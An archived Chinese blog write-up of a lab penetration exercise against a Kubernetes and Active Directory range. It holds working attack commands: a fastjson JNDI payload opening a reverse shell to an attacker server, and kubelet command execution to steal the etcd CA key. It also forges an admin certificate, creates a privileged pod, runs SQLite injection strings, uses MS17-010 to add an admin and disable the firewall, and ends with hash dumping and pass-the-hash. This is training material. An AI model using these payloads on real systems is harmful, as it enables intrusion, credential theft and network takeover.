---
title: 春秋云镜-Rivulet
author: fffffilm
blog_name: fffffilm's learning
blog_url: http://fffffilm.top/
source_url: http://fffffilm.top/2026/12/03/Rivulet
published_at: '2026-12-03'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags:
- k8s
- fastjson
- MS17-010
summary: enjoy learning
license: 版权归原作者所有
content_hash: sha256:de92e67403bd50899cddd96a9a4210003afcb50bc2ac4d81f740ebaba8145365
---

> **原文标题**：春秋云镜-Rivulet
> **作者 / 博客**：fffffilm（[fffffilm's learning](http://fffffilm.top/)）
> **原文链接**：<http://fffffilm.top/2026/12/03/Rivulet>
> **发布日期**：2026-12-03 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

打个靶机

## flag1

扫外网

```
8.146.233.245:22 open
8.146.233.245:8080 open
8.146.233.245:10250 open
8.146.233.245:2379 open
```

8080是个shiro，shiro没有默认key和heapdump。搜索发现2379是k8s里面的etcd服务，10250是个Kubelet API的服务端口，但是访问要ip白名单

尝试后发现能够随便输入账号密码都能登录8080端口的web服务

![image-20260802161622300](./images/01.webp)

一开始以为是用ssti拿shiro key，然后走shiro rce。但是通不了。

抓个包看看，发现create是传的json数据。试一下fastjson，成功了。

![image-20260802164337124](./images/02.webp)

![image-20260802164257018](./images/03.webp)

接下来打jndi

先起一个恶意ldap服务，然后发这个json过去

```json
{
    "title":"test",
    "content":{
        "a":{"@type":"java.lang.Class","val":"com.sun.rowset.JdbcRowSetImpl"},
        "b":{"@type":"com.sun.rowset.JdbcRowSetImpl",
            "dataSourceName":"ldap://VPSIP:1389/Basic/ReverseShell/VPSIP/2333",
            "autoCommit":true}
    }
}
```

![image-20260802170410095](./images/04.webp)

现在是一个容器环境，看一下ip

![image-20261202095825110](./images/05.webp)

扫一下，现在就可以知道其实8080的这个端口是一个容器，映射了到了172.17.0.1，也就是外网主机而已。

![image-20261202100013096](./images/06.webp)

现在可以访问到10250端口了。

![image-20261202095811452](./images/07.webp)

可以扫到一个token，但是权限不高

![image-20261202100425914](./images/08.webp)

然后所有的容器都可以执行命令，而且是root权限

![image-20261202101220414](./images/09.webp)

继续看信息可以发现用的ca证书和挂载的路径在一起，所以我们直接rce拿证书就行。这里的证书只能是kube-apiserver的，因为只有这个的证书是根证书

![image-20261202104822150](./images/10.webp)

```bash
./kubeletctl run "cat /etc/kubernetes/pki/etcd/ca.crt" --namespace kube-system --pod etcd-web --container etcd --server 172.17.0.1 > ca.crt

./kubeletctl run "cat /etc/kubernetes/pki/etcd/ca.key" --namespace kube-system --pod etcd-web --container etcd --server 172.17.0.1 > ca.key
```

![image-20261202105135795](./images/11.webp)

然后做一个管理员证书出来

```bash
openssl genrsa -out film.key 2048
openssl req -new -key film.key -out film.csr -subj '/CN=film/O=system:masters'

openssl x509 -req -in film.csr -CA ca.crt -CAkey ca.key -CAcreateserial -out film.crt -days 365
```

![image-20261202103024973](./images/12.webp)

创建一个特权容器，弄一下挂载宿主机根目录和特权启动，镜像自己选择一个k8s里面有的镜像就行

```bash
curl -k --cert film.crt --key film.key -X POST -H 'Content-Type: application/json' -d '{"apiVersion":"v1","kind":"Pod","metadata":{"name":"test-pod","namespace":"default"},"spec":{"nodeName":"web","hostNetwork":true,"hostPID":true,"restartPolicy":"Never","containers":[{"name":"hostsh","image":"shiro-web:latest","imagePullPolicy":"IfNotPresent","command":["/bin/sh","-c","sleep 36000"],"securityContext":{"privileged":true},"volumeMounts":[{"name":"hostroot","mountPath":"/host"}]}],"volumes":[{"name":"hostroot","hostPath":{"path":"/","type":"Directory"}}]}}' https://192.168.1.56:6443/api/v1/namespaces/default/pods
```

创建成功了

![image-20261202105548381](./images/13.webp)

![image-20261202105804282](./images/14.webp)

## flag2

先给这个宿主机上线一下

```bash
curl -k -X POST -d 'cmd=chroot [CMD]' 'https://172.17.0.1:10250/run/default/test-pod/hostsh'
```

这里的[CMD]改成自己的上线命令

先扫ip

```cmd
./fscan -h 192.168.1.56/24

   ___                              _
  / _ \     ___  ___ _ __ __ _  ___| | __
 / /_\/____/ __|/ __| '__/ _` |/ __| |/ /
/ /_\\_____\__ \ (__| | | (_| | (__|   <
\____/     |___/\___|_|  \__,_|\___|_|\_\
                     fscan version: 1.8.4
start infoscan
(icmp) Target 192.168.1.56    is alive
(icmp) Target 192.168.1.83    is alive
(icmp) Target 192.168.1.112   is alive
(icmp) Target 192.168.1.123   is alive
(icmp) Target 192.168.1.253   is alive
[*] Icmp alive hosts len is: 5
192.168.1.83:445 open
192.168.1.112:445 open
192.168.1.112:139 open
192.168.1.83:139 open
192.168.1.83:135 open
192.168.1.112:135 open
192.168.1.123:22 open
192.168.1.56:22 open
192.168.1.56:8080 open
192.168.1.123:8000 open
192.168.1.83:88 open
192.168.1.56:2379 open
192.168.1.56:10250 open
[*] alive ports len is: 13
start vulscan
[*] NetInfo
[*]192.168.1.112
   [->]WIN-R4DDIB9732K
   [->]192.168.1.112
[+] MS17-010 192.168.1.83       (Windows Server 2016 Standard Evaluation 14393)
[*] NetInfo
[*]192.168.1.83
   [->]dc01
   [->]192.168.1.83
[*] NetBios 192.168.1.83    [+] DC:dc01.MICHA.COM                Windows Server 2016 Standard Evaluation 14393
[*] WebTitle http://192.168.1.56:8080  code:302 len:0      title:None 跳转url: http://192.168.1.56:8080/login;jsessionid=90E449711C20CB2E94D4FBE8AB1D5868
[*] WebTitle http://192.168.1.56:8080/login;jsessionid=90E449711C20CB2E94D4FBE8AB1D5868 code:400 len:277    title:None
[*] NetBios 192.168.1.112   WIN-R4DDIB9732K.MICHA.COM           �Windows Server 2016 Standard Evaluation 14393
[*] WebTitle http://192.168.1.123:8000 code:404 len:22     title:None
[*] WebTitle https://192.168.1.56:10250 code:404 len:19     title:None
```

多了两个主机（这里可能会没扫到域，因为环境有时候会崩掉

整理一下信息（发现DC有永恒之蓝，其实这个靶机已经结束了

> 192.168.1.56 外网
>
> 192.168.1.83 dc01.MICHA.COM
>
> 192.168.1.112 WIN-R4DDIB9732K.MICHA.COM
>
> 192.168.1.123 web服务
>
> 192.168.1.253

还发现根目录有一个Notes,里面有个密码，暂时不知道有没有用

![image-20261202112722038](./images/15.webp)

123的web服务里面提供了web查询相关的东西。

![image-20261202114616138](./images/16.webp)

![image-20261202114512621](./images/17.webp)

测一下可以发现是个sqlite的联合注入

![image-20261202120142290](./images/18.webp)

```cmd
#查表
x' UNION SELECT name,2 FROM sqlite_master WHERE type='table'--
#查字段
x' UNION SELECT sql,2 FROM sqlite_master WHERE type='table' and name='secret'--
#查flag
x' UNION SELECT flag,hint FROM secret --
```

![image-20261202120517117](./images/19.webp)

这里还有个hint说可以解aes来拿密码，但是貌似用不上

## flag4

打永恒之蓝

```bash
use auxiliary/admin/smb/ms17_010_command
set rhosts 192.168.1.83
set COMMAND 'net user film Password@973 /add'
run
set COMMAND 'net localgroup administrators film /add'
run
#这里的rdp没开，要我们自己开一下
set COMMAND 'REG ADD HKLM\SYSTEM\CurrentControlSet\Control\Terminal" "Server /v fDenyTSConnections /t REG_DWORD /d 00000000 /f'
run
#关闭防火墙
set COMMAND 'netsh firewall set opmode disable'
run
```

![image-20261202123618232](./images/20.webp)

但是rdp没登上去

![image-20261202124532706](./images/21.webp)

好像是windows的策略问题，换成这个就可以登录了。可以登上去用mimikatz来dump哈希

```bash
xfreerdp /v:192.168.1.83 /u:film /p:"Password@973" /cert:ignore /sec:nla /tls:seclevel:0 /drive:/root/Desktop/tmp
```

![image-20261202125607363](./images/22.webp)

或者直接用账号密码来rce也行

```
nxc smb 192.168.1.83 -u 'film' -p 'Password@973' -x 'type C:\Users\Administrator\Desktop\flag4.txt'
```

![image-20261202125409067](./images/23.webp)

dump哈希

```bash
python secretsdump.py 'film:Password@973'@192.168.1.83
```

![image-20261202130447820](./images/24.webp)

## flag3

打pth

```bash
impacket-smbexec -hashes :015f5d04d14d053508d14ac11d6496bb MICHA.COM/[email protected] -codec gbk
```

![image-20261202130332901](./images/25.webp)

## 参考文章

> [春秋云境 Rivulet - 信息安全知识库](https://wx.secv.cc/archives/47822)
>
> [Rivulet-春秋云镜 - Anaxa - 博客园](https://www.cnblogs.com/Anaxa/p/22552787)
